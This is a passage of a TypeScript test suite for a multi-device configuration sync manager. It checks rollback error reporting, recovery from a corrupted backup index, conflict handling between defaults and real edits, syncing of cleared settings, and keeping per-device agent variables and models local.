    expect(adapterB.commandsRoles.get('command:big')?.content).toBe('v2-oversized')
    expect(adapterB.commandsRoles.get('command:small')?.content).toBe('small-v2')
    expect(adapterB.commandsRoles.has('command:delete-me')).toBe(false)
  })

  it('propagates failed and deferred SyncApplyResult outcomes from custom adapter restoreBackupState and forwards retryItems (#7569)', async () => {
    const dirA = await makeTempDir('kettu-rollback-7569-a-')
    const dirB = await makeTempDir('kettu-rollback-7569-b-')
    const vault = new FakeSyncVaultServer()
    const adapterA = new InMemoryHostAdapter()
    const baseB = new InMemoryHostAdapter()
    adapterA.memories.set('global:m1', {
      kind: 'memory',
      layer: 'global',
      id: 'm1',
      title: 'M1',
      description: 'First memory',
      body: 'v1',
      source: { agentId: null, sessionId: null },
      updatedAt: 100,
    })
    adapterA.memories.set('global:m2', {
      kind: 'memory',
      layer: 'global',
      id: 'm2',
      title: 'M2',
      description: 'Second memory',
      body: 'v1',
      source: { agentId: null, sessionId: null },
      updatedAt: 100,
    })

    const restoreCalls: Array<SyncRestoreContext | undefined> = []
    let nextRestoreResult: SyncApplyResult | void = undefined
    const customAdapterB: LocalSyncAdapter = {
      readLocalInput: () => baseB.readLocalInput(),
      applyRemoteChanges: (batch) => baseB.applyRemoteChanges(batch),
      restoreBackupState: async (snapshotState, context) => {
        restoreCalls.push(context ? structuredClone(context) : undefined)
        if (nextRestoreResult !== undefined) {
          return nextRestoreResult
        }
        await baseB.restoreBackupState(snapshotState)
      },
    }

    let clock = 1_700_000_000_000
    const nextClock = () => (clock += 1_000)

    const managerA = new ConfigSyncManager({
      accountId: 'acc-7569-mgr',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: new InMemorySyncKeyStore(),
      backend: vault,
      adapter: adapterA,
      enabledDomains: ['memory'],
      requireExecutableGate: false,
      now: nextClock,
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc-7569-mgr',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: new InMemorySyncKeyStore(),
      backend: vault,
      adapter: customAdapterB,
      enabledDomains: ['memory'],
      requireExecutableGate: false,
      now: nextClock,
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    expect((await managerA.sync()).status).toBe('ok')
    expect((await managerB.sync()).status).toBe('ok')

    // Device A updates m1; Device B pulls and saves a pre-sync backup snapshot.
    adapterA.memories.set('global:m1', {
      ...adapterA.memories.get('global:m1')!,
      body: 'v2',
      updatedAt: 200,
    })
    expect((await managerA.sync()).status).toBe('ok')
    const pullRes = await managerB.sync()
    expect(pullRes.status).toBe('ok')
    expect(pullRes.backupCreated).not.toBeNull()
    const snapshotId = pullRes.backupCreated!.id

    // 1. Fully failed SyncApplyResult returned directly by a custom adapter rejects with snapshot.
    nextRestoreResult = {
      upserts: [
        {
          domain: 'memory',
          itemId: 'global:m1',
          status: 'failed',
          reason: 'agent_host_unavailable',
        },
      ],
    }
    let failedErr: unknown = null
    try {
      await managerB.rollback(snapshotId)
    } catch (error) {
      failedErr = error
    }
    expect(failedErr).toBeInstanceOf(SyncRollbackError)
    const errFailed = failedErr as SyncRollbackError
    expect(errFailed.status).toBe('failed')
    expect(errFailed.code).toBe('sync_rollback_failed')
    expect(errFailed.snapshot?.id).toBe(snapshotId)
    expect(errFailed.appliedCount).toBe(0)
    expect(errFailed.failed).toEqual([
      {
        operation: 'upsert',
        domain: 'memory',
        itemId: 'global:m1',
        status: 'failed',
        reason: 'agent_host_unavailable',
      },
    ])
    expect(errFailed.retryItems).toEqual(errFailed.failed)

    // 2. Mixed SyncApplyResult distinguishes partial completion and identifies failed + deferred retries.
    nextRestoreResult = {
      upserts: [
        { domain: 'memory', itemId: 'global:m1', status: 'applied' },
        {
          domain: 'memory',
          itemId: 'global:m2',
          status: 'deferred',
          reason: 'external_memory_backend',
        },
      ],
      deletes: [
        { domain: 'memory', itemId: 'global:extra', status: 'failed', reason: 'delete_failed' },
      ],
    }
    let partialErr: unknown = null
    try {
      await managerB.rollback(snapshotId)
    } catch (error) {
      partialErr = error
    }
    expect(partialErr).toBeInstanceOf(SyncRollbackError)
    const errPartial = partialErr as SyncRollbackError
    expect(errPartial.status).toBe('partial')
    expect(errPartial.code).toBe('sync_rollback_partial')
    expect(errPartial.snapshot?.id).toBe(snapshotId)
    expect(errPartial.appliedCount).toBe(1)
    expect(errPartial.applied).toEqual([
      { operation: 'upsert', domain: 'memory', itemId: 'global:m1' },
    ])
    expect(errPartial.failed).toEqual([
      {
        operation: 'delete',
        domain: 'memory',
        itemId: 'global:extra',
        status: 'failed',
        reason: 'delete_failed',
      },
    ])
    expect(errPartial.deferred).toEqual([
      {
        operation: 'upsert',
        domain: 'memory',
        itemId: 'global:m2',
        status: 'deferred',
        reason: 'external_memory_backend',
      },
    ])
    expect(errPartial.retryItems).toEqual([...errPartial.failed, ...errPartial.deferred])

    // 3. Passing retryItems forwards them into restoreBackupState context and succeeds when applied.
    nextRestoreResult = {
      upserts: [{ domain: 'memory', itemId: 'global:m2', status: 'applied' }],
      deletes: [{ domain: 'memory', itemId: 'global:extra', status: 'applied' }],
    }
    const rolled = await managerB.rollback(snapshotId, { retryItems: errPartial.retryItems })
    expect(rolled.id).toBe(snapshotId)
    expect(restoreCalls[restoreCalls.length - 1]?.retryItems).toEqual(errPartial.retryItems)
  })

  it('recovers backup index on corrupt index.json and blocks sync apply without data loss on unreadable index.json (#7570)', async () => {
    const dirA = await makeTempDir('kettu-backup-index-7570-a-')
    const dirB = await makeTempDir('kettu-backup-index-7570-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    let clock = 1_700_900_000_000

    const adapterA = new InMemoryHostAdapter()
    const adapterB = new InMemoryHostAdapter()

    const managerA = new ConfigSyncManager({
      accountId: 'acc-7570',
      deviceId: 'dev-a',
      dataDir: dirA,
      backend: vault,
      keyStore: keyStoreA,
      adapter: adapterA,
      enabledDomains: ['commands-roles'],
      requireExecutableGate: false,
      now: () => (clock += 1_000),
    })
    const { recoveryCode } = await managerA.initializeNewKey()

    const managerB = new ConfigSyncManager({
      accountId: 'acc-7570',
      deviceId: 'dev-b',
      dataDir: dirB,
      backend: vault,
      keyStore: keyStoreB,
      adapter: adapterB,
      enabledDomains: ['commands-roles'],
      requireExecutableGate: false,
      now: () => (clock += 1_000),
    })
    await managerB.importRecoveryCode(recoveryCode)

    const setCommand = (content: string): void => {
      adapterA.commandsRoles.set('command:deploy', {
        id: 'deploy',
        kind: 'command',
        name: 'deploy',
        content,
      })
    }

    // Pull two changes onto Device B so two backups exist on disk.
    setCommand('v0')
    expect((await managerA.sync()).status).toBe('ok')
    expect((await managerB.sync()).status).toBe('ok')
    setCommand('v1')
    expect((await managerA.sync()).status).toBe('ok')
    expect((await managerB.sync()).status).toBe('ok')

    setCommand('v2')
    expect((await managerA.sync()).status).toBe('ok')
    expect((await managerB.sync()).status).toBe('ok')

    const initialBackups = await managerB.listBackups()
    expect(initialBackups.length).toBe(2)

    // 1. Corrupt backups/index.json on Device B; the next pull must rebuild the index with all 3 backups.
    const backupIndexPath = join(dirB, 'backups', 'index.json')
    await writeFile(backupIndexPath, '{', 'utf8')

    setCommand('v3')
    expect((await managerA.sync()).status).toBe('ok')
    const pull3 = await managerB.sync()
    expect(pull3.status).toBe('ok')
    expect(adapterB.commandsRoles.get('command:deploy')?.content).toBe('v3')
    const afterCorruptBackups = await managerB.listBackups()
    expect(afterCorruptBackups.map((b) => b.id)).toEqual([
      pull3.backupCreated!.id,
      ...initialBackups.map((b) => b.id),
    ])

    // 2. Replace backups/index.json with a directory (real OS EISDIR): sync must fail without advancing
    // cursor or applying the remote change, while getStatus() still resolves and surfaces the error.
    const validIndexBackup = await readFile(backupIndexPath, 'utf8')
    const cursorBeforeUnreadable = (await managerB.getStatus()).cursor
    await rm(backupIndexPath)
    await mkdir(backupIndexPath)

    setCommand('v4')
    expect((await managerA.sync()).status).toBe('ok')
    const failedPull = await managerB.sync()
    expect(failedPull.status).toBe('error')
    expect(adapterB.commandsRoles.get('command:deploy')?.content).toBe('v3')

    const statusDuringFailure = await managerB.getStatus()
    expect(statusDuringFailure.cursor).toBe(cursorBeforeUnreadable)
    expect(statusDuringFailure.backupCount).toBe(0)
    expect(statusDuringFailure.error).toContain('Could not read sync backup index')

    // 3. Restore valid index.json: earlier backups are still intact and the deferred pull succeeds.
    await rm(backupIndexPath, { recursive: true, force: true })
    await writeFile(backupIndexPath, validIndexBackup, 'utf8')
    const recoveredPull = await managerB.sync()
    expect(recoveredPull.status).toBe('ok')
    expect(adapterB.commandsRoles.get('command:deploy')?.content).toBe('v4')
    expect((await managerB.listBackups()).map((b) => b.id)).toEqual([
      recoveredPull.backupCreated!.id,
      ...afterCorruptBackups.map((b) => b.id),
    ])

    // Earlier backup from before index corruption remains rollback-capable.
    const secondBackup = initialBackups[0]!
    await managerB.rollback(secondBackup.id)
    expect(adapterB.commandsRoles.get('command:deploy')?.content).toBe('v1')
  })
})

describe('ConfigSyncManager untouched defaults never beat real edits (#8679)', () => {
  type Appearance = Record<string, unknown>

  /** Two devices synced on a build without sidebarStyle, then upgraded to one that has it. */
  async function upgradedPair() {
    const vault = new FakeSyncVaultServer('kettu-cloud')
    let clock = 1_708_000_000_000
    const makeDevice = async (deviceId: string) => {
      const adapter = new InMemoryHostAdapter()
      adapter.settings = { appearance: { theme: 'dark' } }
      const manager = new ConfigSyncManager({
        accountId: 'acc-8679',
        deviceId,
        dataDir: await makeTempDir(`kettu-sync-8679-${deviceId}-`),
        keyStore: new InMemorySyncKeyStore(),
        backend: vault,
        adapter,
        enabledDomains: ['settings'],
        now: () => (clock += 100),
      })
      const appearance = (): Appearance => adapter.settings.appearance as Appearance
      const sync = async () => {
        const result = await manager.sync()
        expect(result.status).toBe('ok')
        return result
      }
      return { adapter, manager, appearance, sync }
    }
    const a = await makeDevice('dev_a')
    const b = await makeDevice('dev_b')
    await a.manager.initializeNewKey()
    await a.sync()
    await b.manager.acceptKeyHandoff(await a.manager.createKeyHandoff('dev_b'))
    await b.sync()
    await a.sync()
    a.appearance().sidebarStyle = DEFAULT_SETTINGS.appearance.sidebarStyle
    b.appearance().sidebarStyle = DEFAULT_SETTINGS.appearance.sidebarStyle
    return { a, b }
  }

  it('keeps a remote edit when this device only holds the new default', async () => {
    const { a, b } = await upgradedPair()
    // Unrelated edits put B's clock ahead of A's, so only the default's own clock can save A's edit.
    b.appearance().zoom = 1.25
    await b.sync()
    delete b.appearance().sidebarStyle
    b.appearance().zoom = 1.5
    await b.sync()
    b.appearance().sidebarStyle = DEFAULT_SETTINGS.appearance.sidebarStyle

    a.appearance().sidebarStyle = 'activity'
    await a.sync()
    await b.sync()
    await a.sync()
    expect(a.appearance().sidebarStyle).toBe('activity')
    expect(b.appearance().sidebarStyle).toBe('activity')

    // Going back to the default by hand is a real edit and reaches the other device.
    b.appearance().sidebarStyle = 'classic'
    await b.sync()
    await a.sync()
    expect(a.appearance().sidebarStyle).toBe('classic')
  })

  it('keeps a local edit when the other device uploaded the new default first', async () => {
    const { a, b } = await upgradedPair()
    a.appearance().sidebarStyle = 'activity'
    b.appearance().zoom = 1.25
    b.appearance().codeBlockWrap = true
    await b.sync()
    await a.sync()
    await b.sync()
    expect(a.appearance().sidebarStyle).toBe('activity')
    expect(b.appearance().sidebarStyle).toBe('activity')
  })

  it('converges untouched values on a later default without outranking a real edit', async () => {
    const { a, b } = await upgradedPair()
    await a.sync()
    await b.sync()
    await a.sync()
    expect((await a.sync()).pushed).toBe(0)
    expect((await b.sync()).pushed).toBe(0)

    const original = DEFAULT_SETTINGS.appearance.sidebarStyle
    try {
      // A later version changes the default, and both devices still follow it.
      DEFAULT_SETTINGS.appearance.sidebarStyle = 'activity'
      a.appearance().sidebarStyle = 'activity'
      await a.sync()
      await b.sync()
      expect(b.appearance().sidebarStyle).toBe('activity')

      b.appearance().sidebarStyle = 'classic'
      await b.sync()
      await a.sync()
      expect(a.appearance().sidebarStyle).toBe('classic')
    } finally {
      DEFAULT_SETTINGS.appearance.sidebarStyle = original
    }
  })

  it('does not let a changed default overwrite an edit it has not pulled yet', async () => {
    const { a, b } = await upgradedPair()
    a.appearance().textSize = 15
    b.appearance().textSize = 15
    const original = DEFAULT_SETTINGS.appearance.textSize
    try {
      DEFAULT_SETTINGS.appearance.textSize = 15
      await a.sync()
      await b.sync()
      await a.sync()

      a.appearance().textSize = 18
      await a.sync()
      // B's next version moves the default before B has seen A's edit.
      DEFAULT_SETTINGS.appearance.textSize = 16
      b.appearance().textSize = 16
      await b.sync()
      await a.sync()
      expect(a.appearance().textSize).toBe(18)
      expect(b.appearance().textSize).toBe(18)
    } finally {
      DEFAULT_SETTINGS.appearance.textSize = original
    }
  })
})

describe('ConfigSyncManager syncs cleared settings (#9067)', () => {
  const FONT = 'terminal.fontFamily'

  async function setup() {
    const vault = new FakeSyncVaultServer('kettu-cloud')
    let clock = 1_709_000_000_000
    const makeDevice = async (deviceId: string, settings: Record<string, unknown>) => {
      const adapter = new InMemoryHostAdapter()
      adapter.settings = settings
      const dataDir = await makeTempDir(`kettu-sync-9067-${deviceId}-`)
      const keyStore = new InMemorySyncKeyStore()
      const start = () =>
        new ConfigSyncManager({
          accountId: 'acc-9067',
          deviceId,
          dataDir,
          keyStore,
          backend: vault,
          adapter,
          enabledDomains: ['settings'],
          now: () => (clock += 100),
        })
      const device = {
        adapter,
        manager: start(),
        statePath: join(dataDir, 'state.json'),
        restart: () => (device.manager = start()),
        terminal: () => adapter.settings.terminal as Record<string, unknown>,
        // Like the settings store, which drops the key when it is given null.
        font: () => device.terminal().fontFamily ?? undefined,
        sync: async () => {
          const result = await device.manager.sync()
          expect(result.error).toBeUndefined()
          expect(result.status).toBe('ok')
          return result
        },
      }
      return device
    }
    const terminal = (fontFamily?: string) => ({
      terminal: { fontSize: 12, ...(fontFamily ? { fontFamily } : {}) },
    })
    const pairKey = async (
      from: Awaited<ReturnType<typeof makeDevice>>,
      to: Awaited<ReturnType<typeof makeDevice>>,
      deviceId: string,
    ) => to.manager.acceptKeyHandoff(await from.manager.createKeyHandoff(deviceId))
    return { vault, makeDevice, terminal, pairKey }
  }

  async function syncedPair(font?: string) {
    const { makeDevice, terminal, pairKey, vault } = await setup()
    const a = await makeDevice('dev_a', { ...terminal(font), general: { defaultAgent: 'codex' } })
    const b = await makeDevice('dev_b', { ...terminal(), general: { defaultAgent: 'codex' } })
    await a.manager.initializeNewKey()
    await a.sync()
    await pairKey(a, b, 'dev_b')
    await b.sync()
    await a.sync()
    expect(b.font()).toBe(font)
    return { a, b, vault, makeDevice, terminal, pairKey }
  }

  it('clears the setting on the other device, and takes it again once it is set', async () => {
    const { a, b } = await syncedPair('Menlo')
    delete a.terminal().fontFamily
    expect((await a.sync()).pushed).toBe(1)
    await b.sync()
    expect(b.font()).toBeUndefined()
    expect((await b.sync()).pushed).toBe(0)
    expect((await a.sync()).pushed).toBe(0)

    b.terminal().fontFamily = 'Fira Code'
    await b.sync()
    await a.sync()
    expect(a.font()).toBe('Fira Code')
    expect(b.font()).toBe('Fira Code')
  })

  it('marks nothing as cleared for a setting that was never set', async () => {
    const { a, b } = await syncedPair()
    await a.sync()
    await b.sync()
    for (const device of [a, b]) {
      expect(await readFile(device.statePath, 'utf8')).not.toContain(FONT)
    }
  })

  it('leaves the other device alone when the value only makes sense here', async () => {
    const { a, b } = await syncedPair('Menlo')
    a.adapter.settings.general = { defaultAgent: 'codex~work' }
    expect((await a.sync()).pushed).toBe(0)
    await b.sync()
    expect(b.adapter.settings.general).toEqual({ defaultAgent: 'codex' })
    expect(a.adapter.settings.general).toEqual({ defaultAgent: 'codex~work' })
  })

  it('keeps settings of a newer version that this one does not know', async () => {
    const { a } = await syncedPair('Menlo')
    const state = JSON.parse(await readFile(a.statePath, 'utf8'))
    const unknown = { value: 'x', lamport: 1, updatedAt: 1, deviceId: 'dev_new' }
    state.settingsGroups.terminal.fields['terminal.fromTheFuture'] = unknown
    await writeFile(a.statePath, JSON.stringify(state))
    a.restart()
    delete a.terminal().fontFamily
    await a.sync()
    const after = JSON.parse(await readFile(a.statePath, 'utf8'))
    expect(after.settingsGroups.terminal.fields['terminal.fromTheFuture']).toEqual(unknown)
    expect(after.settingsGroups.terminal.fields[FONT].value).toBeNull()
  })

  it('applies a waiting value instead of taking its absence for a clear', async () => {
    const { a, b } = await syncedPair('Menlo')
    const state = JSON.parse(await readFile(b.statePath, 'utf8'))
    const group = state.settingsGroups.terminal
    group.pendingApplyFields = { [FONT]: group.fields[FONT] }
    delete group.fields[FONT]
    await writeFile(b.statePath, JSON.stringify(state))
    delete b.terminal().fontFamily
    b.restart()
    await b.sync()
    await a.sync()
    expect(b.font()).toBe('Menlo')
    expect(a.font()).toBe('Menlo')
  })

  it('keeps a value that was never synced when the cloud holds a clear', async () => {
    const { a, makeDevice, terminal, pairKey } = await syncedPair('Menlo')
    delete a.terminal().fontFamily
    await a.sync()

    // Once on a first sync, once when the settings were tracked before they met the cloud's.
    for (const deviceId of ['dev_c', 'dev_d']) {
      const joining = await makeDevice(deviceId, terminal('Fira Code'))
      if (deviceId === 'dev_d') {
        delete a.terminal().fontFamily
        await a.sync()
        joining.manager.updateDomainConfig([], {
          botPersonas: false,
          routines: false,
          sshBookmarks: false,
          modelProviders: false,
        })
      }
      await pairKey(a, joining, deviceId)
      await joining.sync()
      if (deviceId === 'dev_d') {
        joining.manager.updateDomainConfig(['settings'], {
          botPersonas: false,
          routines: false,
          sshBookmarks: false,
          modelProviders: false,
        })
        await joining.sync()
      }
      expect(joining.font()).toBe('Fira Code')
      await a.sync()
      expect(a.font()).toBe('Fira Code')
    }
  })

  it('names a key mismatch, and no other failure (#8358)', async () => {
    const { vault, makeDevice, terminal } = await syncedPair('Menlo')
    const other = await makeDevice('dev_other', terminal())
    await other.manager.initializeNewKey()
    expect((await other.manager.sync()).status).toBe('error')
    expect((await other.manager.getStatus()).errorCode).toBe('key_mismatch')

    const list = vi.spyOn(vault, 'list').mockRejectedValue(new Error('fetch failed'))
    expect((await other.manager.sync()).status).toBe('error')
    expect((await other.manager.getStatus()).error).toBe('fetch failed')
    expect((await other.manager.getStatus()).errorCode).toBeUndefined()
    list.mockRestore()
  })
})

describe('ConfigSyncManager syncs cleared start modes (#9189)', () => {
  /** Devices with the app's own settings store and adapter, which apply start modes one by one. */
  async function setup() {
    const vault = new FakeSyncVaultServer('kettu-cloud')
    let clock = 1_710_000_000_000
    const makeDevice = async (deviceId: string) => {
      const dir = await makeTempDir(`kettu-sync-9189-${deviceId}-`)
      const settings = await SettingsStore.load(dir)
      const statePath = join(dir, 'sync', 'state.json')
      const start = () =>
        new ConfigSyncManager({
          accountId: 'acc-9189',
          deviceId,
          dataDir: join(dir, 'sync'),
          keyStore,
          backend: vault,
          adapter: new DesktopLocalSyncAdapter({ userDataPath: dir, settings }),
          enabledDomains: ['settings'],
          now: () => (clock += 100),
        })
      const keyStore = new InMemorySyncKeyStore()
      const device = {
        manager: start(),
        statePath,
        restart: () => (device.manager = start()),
        set: (startModes: Record<string, string | null>) => settings.update({ startModes }),
        modes: () => settings.get().startModes,
        sync: async () => {
          const result = await device.manager.sync()
          expect(result.error).toBeUndefined()
          expect(result.status).toBe('ok')
          return result
        },
      }
      return device
    }
    const a = await makeDevice('dev_a')
    const b = await makeDevice('dev_b')
    await a.manager.initializeNewKey()
    await b.manager.acceptKeyHandoff(await a.manager.createKeyHandoff('dev_b'))
    return { a, b, vault }
  }

  async function syncedPair() {
    const pair = await setup()
    pair.a.set({ 'claude-code': 'plan', codex: 'read-only' })
    await pair.a.sync()
    await pair.b.sync()
    await pair.a.sync()
    expect(pair.b.modes()).toEqual({ 'claude-code': 'plan', codex: 'read-only' })
    return pair
  }

  it('clears the mode on the other device, which does not send it back', async () => {
    const { a, b } = await syncedPair()
    b.set({ 'codex~work': 'read-only' })
    a.set({ 'claude-code': null })
    await a.sync()
    await b.sync()
    expect(b.modes()).toEqual({ codex: 'read-only', 'codex~work': 'read-only' })

    expect((await b.sync()).pushed).toBe(0)
    expect((await a.sync()).pushed).toBe(0)
    expect(a.modes()).toEqual({ codex: 'read-only' })
  })

  it('clears a mode synced before the ids of synced items were kept', async () => {
    const { a, b } = await syncedPair()
    const state = JSON.parse(await readFile(b.statePath, 'utf8'))
    for (const group of Object.values<Record<string, unknown>>(state.settingsGroups)) {
      delete group.syncedItems
    }
    await writeFile(b.statePath, JSON.stringify(state))
    b.restart()
    a.set({ 'claude-code': null })
    await a.sync()
    await b.sync()
    expect(b.modes()).toEqual({ codex: 'read-only' })
  })

  it('keeps modes that were never synced, on a first sync and later', async () => {
    const { a, b } = await setup()
    a.set({ codex: 'read-only' })
    b.set({ 'claude-code': 'plan' })
    await a.sync()
    await b.sync()
    expect(b.modes()).toEqual({ 'claude-code': 'plan', codex: 'read-only' })
    await b.sync()
    await a.sync()
    expect(a.modes()).toEqual({ 'claude-code': 'plan', codex: 'read-only' })

    // Set on B while A's later changes win over B's whole value.
    b.set({ grok: 'plan' })
    a.set({ codex: null })
    await a.sync()
    a.set({ 'claude-code': 'acceptEdits' })
    await a.sync()
    await b.sync()
    expect(b.modes()).toEqual({ 'claude-code': 'acceptEdits', grok: 'plan' })
    await b.sync()
    await a.sync()
    expect(a.modes()).toEqual({ 'claude-code': 'acceptEdits', grok: 'plan' })
  })

  it('clears the mode when the change is first met by an upload', async () => {
    const { a, b, vault } = await syncedPair()
    // A's clear lands after B listed the changes, so B's upload runs into it.
    b.set({ grok: 'plan' })
    const list = vault.list.bind(vault)
    vi.spyOn(vault, 'list').mockImplementationOnce(async (params) => {
      const before = await list(params)
      a.set({ 'claude-code': null })
      await a.sync()
      a.set({ codex: 'auto' })
      await a.sync()
      return before
    })
    await b.sync()
    expect(b.modes()).toEqual({ codex: 'auto', grok: 'plan' })
    await b.sync()
    await a.sync()
    expect(a.modes()).toEqual({ codex: 'auto', grok: 'plan' })
  })
})

describe('ConfigSyncManager keeps variables of added agents on their device (#9300)', () => {
  type AgentEnv = Record<string, Record<string, string>>

  async function pair() {
    const vault = new FakeSyncVaultServer('kettu-cloud')
    let clock = 1_712_000_000_000
    const makeDevice = async (deviceId: string) => {
      const dir = await makeTempDir(`kettu-sync-9300-${deviceId}-`)
      const settings = await SettingsStore.load(dir)
      const keyStore = new InMemorySyncKeyStore()
      const env: AgentEnv = {}
      const adapter = new DesktopLocalSyncAdapter({
        userDataPath: dir,
        settings,
        marketKeys: {
          isReadOnly: () => false,
          contentsForHost: () => ({
            values: {},
            oauth: {},
            agentEnv: structuredClone(env),
            pluginSecrets: {},
          }),
          applySyncSecrets: async (patch) => {
            for (const [id, values] of Object.entries(patch.agentEnv ?? {})) {
              if (values === null) delete env[id]
              else env[id] = values
            }
          },
        },
      })
      const start = () =>
        new ConfigSyncManager({
          accountId: 'acc-9300',
          deviceId,
          dataDir: join(dir, 'sync'),
          keyStore,
          backend: vault,
          adapter,
          enabledDomains: ['secrets'],
          now: () => (clock += 100),
        })
      const device = {
        manager: start(),
        adapter,
        keyStore,
        env,
        statePath: join(dir, 'sync', 'state.json'),
        restart: () => (device.manager = start()),
        sync: async () => {
          const result = await device.manager.sync()
          expect(result.error).toBeUndefined()
          expect(result.status).toBe('ok')
          expect(result.conflicts).toEqual([])
          return result
        },
      }
      return device
    }
    const a = await makeDevice('dev_a')
    const b = await makeDevice('dev_b')
    await a.manager.initializeNewKey()
    await b.manager.acceptKeyHandoff(await a.manager.createKeyHandoff('dev_b'))
    return { a, b, vault }
  }

  const WORK = 'agent-env:codex~work'
  const wireId = encodeSyncItemId(WORK)

  it('neither sends them nor takes a change or a clear of the same id', async () => {
    const { a, b, vault } = await pair()
    a.env.codex = { REGION: 'one' }
    a.env['codex~work'] = { REGION: 'a-work' }
    await a.sync()
    await b.sync()
    expect(b.env).toEqual({ codex: { REGION: 'one' } })
    expect(vault.store.has(`secrets\0${wireId}`)).toBe(false)

    b.env['codex~work'] = { REGION: 'b-work' }
    await b.sync()
    await a.sync()
    expect(a.env['codex~work']).toEqual({ REGION: 'a-work' })

    delete b.env['codex~work']
    b.env.codex = { REGION: 'two' }
    await b.sync()
    await a.sync()
    expect(a.env).toEqual({ codex: { REGION: 'two' }, 'codex~work': { REGION: 'a-work' } })

    // The default agent's own still clear everywhere.
    delete a.env.codex
    await a.sync()
    await b.sync()
    expect(b.env).toEqual({})
  })

  it('leaves alone what an earlier version uploaded, and what it still changes there', async () => {
    const { a, b, vault } = await pair()
    a.env.codex = { REGION: 'one' }
    await a.sync()
    await b.sync()

    const { masterKey } = (await a.keyStore.loadKey('acc-9300'))!
    const value: PortableSecretItem = {
      kind: 'agent_env',
      agentId: 'codex~work',
      env: { REGION: 'cloud' },
    }
    const upload = async (lamport: number) => {
      const { ciphertext } = encryptSyncJson({
        masterKey,
        accountId: 'acc-9300',
        domain: 'secrets',
        schemaVersion: CONFIG_SYNC_SCHEMA_VERSION,
        itemId: wireId,
        vaultGeneration: vault.vaultGeneration,
        payload: {
          kind: 'collection_item',
          itemId: WORK,
          value,
          lamport,
          updatedAt: 1_712_000_000_000 + lamport,
          deviceId: 'dev_old',
          baseChecksum: null,
        },
      })
      const put = await vault.put({
        domain: 'secrets',
        itemId: wireId,
        schemaVersion: CONFIG_SYNC_SCHEMA_VERSION,
        vaultGeneration: vault.vaultGeneration,
        ciphertext,
        deviceId: 'dev_old',
      })
      if (!put.ok) throw new Error(put.reason)
      return put
    }
    const put = await upload(50)
    // Both devices have synced it, as the earlier version recorded that.
    for (const device of [a, b]) {
      device.env['codex~work'] = { REGION: `${device === a ? 'a' : 'b'}-work` }
      const state = JSON.parse(await readFile(device.statePath, 'utf8'))
      const [key, entry] = Object.entries<Record<string, unknown>>(state.items).find(([each]) =>
        each.includes('agent-env:codex'),
      )!
      state.items[key.replace('agent-env:codex', WORK)] = {
        ...entry,
        etag: put.etag,
        revision: put.revision,
        remoteItemId: wireId,
        record: { ...(entry.record as object), itemId: WORK },
      }
      state.cursor = put.revision
      await writeFile(device.statePath, JSON.stringify(state))
      device.restart()
    }
    const stored = () => vault.store.get(`secrets\0${wireId}`)

    expect((await a.sync()).deleted).toBe(0)
    delete a.env['codex~work']
    expect((await a.sync()).deleted).toBe(0)
    expect(stored()).toMatchObject({ deleted: false, revision: put.revision })
    await b.sync()
    expect(b.env['codex~work']).toEqual({ REGION: 'b-work' })

    await upload(60)
    await a.sync()
    await b.sync()
    expect(a.env['codex~work']).toBeUndefined()
    expect(b.env['codex~work']).toEqual({ REGION: 'b-work' })

    await vault.delete({
      domain: 'secrets',
      itemId: wireId,
      vaultGeneration: vault.vaultGeneration,
    })
    await b.sync()
    expect(b.env['codex~work']).toEqual({ REGION: 'b-work' })

    // A conflict kept from before is settled through the adapter, which takes neither side.
    await b.adapter.applyRemoteChanges({
      settings: {},
      upserts: [{ domain: 'secrets', itemId: WORK, value }],
      deletes: [],
    })
    await b.adapter.applyRemoteChanges({
      settings: {},
      upserts: [],
      deletes: [{ domain: 'secrets', itemId: WORK }],
    })
    expect(b.env['codex~work']).toEqual({ REGION: 'b-work' })
  })
})

describe('ConfigSyncManager keeps what belongs to added agents (#9200)', () => {
  const MODELS = { codex: ['gpt-a'], 'claude-code': ['glm-a'] }
  const TIERS = { 'codex:gpt-a': 'fast', 'claude-code:glm-a': 'strong' } as const

  /** What 0.1.95 and earlier do: the cloud's value replaces the whole setting. */
  class OldAdapter extends DesktopLocalSyncAdapter {
    constructor(private readonly own: ConstructorParameters<typeof DesktopLocalSyncAdapter>[0]) {
      super(own)
    }

    override async applyRemoteChanges(batch: SyncApplyBatch) {
      const result = await super.applyRemoteChanges(batch)
      const workflow = Object.fromEntries(
        (['customModels', 'customModelTiers'] as const)
          .filter((field) => Object.hasOwn(batch.settings, `workflow.${field}`))
          .map((field) => [field, batch.settings[`workflow.${field}`]]),
      )
      if (Object.keys(workflow).length > 0) this.own.settings.update({ workflow })
      return result
    }
  }

  async function syncedPair(options: { oldB?: boolean } = {}) {
    const vault = new FakeSyncVaultServer('kettu-cloud')
    let clock = 1_711_000_000_000
    const makeDevice = async (deviceId: string, old = false) => {
      const dir = await makeTempDir(`kettu-sync-9200-${deviceId}-`)
      const settings = await SettingsStore.load(dir)
      const Adapter = old ? OldAdapter : DesktopLocalSyncAdapter
      const manager = new ConfigSyncManager({
        accountId: 'acc-9200',
        deviceId,
        dataDir: join(dir, 'sync'),
        keyStore: new InMemorySyncKeyStore(),
        backend: vault,
        adapter: new Adapter({ userDataPath: dir, settings }),
        enabledDomains: ['settings', 'mcp', 'skills'],
        now: () => (clock += 100),
      })
      return {
        manager,
        settings,
        workflow: () => settings.get().workflow,
        // Adds an agent's items, or replaces those of the agents given.
        set: (models: Record<string, string[]>, tiers: Record<string, CustomModelTier>) =>
          settings.update({ workflow: { customModels: models, customModelTiers: tiers } }),
        sync: async () => {
          const result = await manager.sync()
          expect(result.error).toBeUndefined()
          expect(result.status).toBe('ok')
          return result
        },
      }
    }
    const a = await makeDevice('dev_a')
    const b = await makeDevice('dev_b', options.oldB)
    await a.manager.initializeNewKey()
    await b.manager.acceptKeyHandoff(await a.manager.createKeyHandoff('dev_b'))
    a.set({ ...MODELS }, { ...TIERS })
    await a.sync()
    await b.sync()
    await a.sync()
    expect(b.workflow().customModels).toEqual(MODELS)
    expect(b.workflow().customModelTiers).toEqual(TIERS)
    return { a, b }
  }

  // Both devices have an added agent of the same id, and one of their own.
  const ownItems = (name: string) => ({
    models: { 'codex~work': [`${name}-work`], [`codex~${name}`]: [`${name}-only`] },
    tiers: {
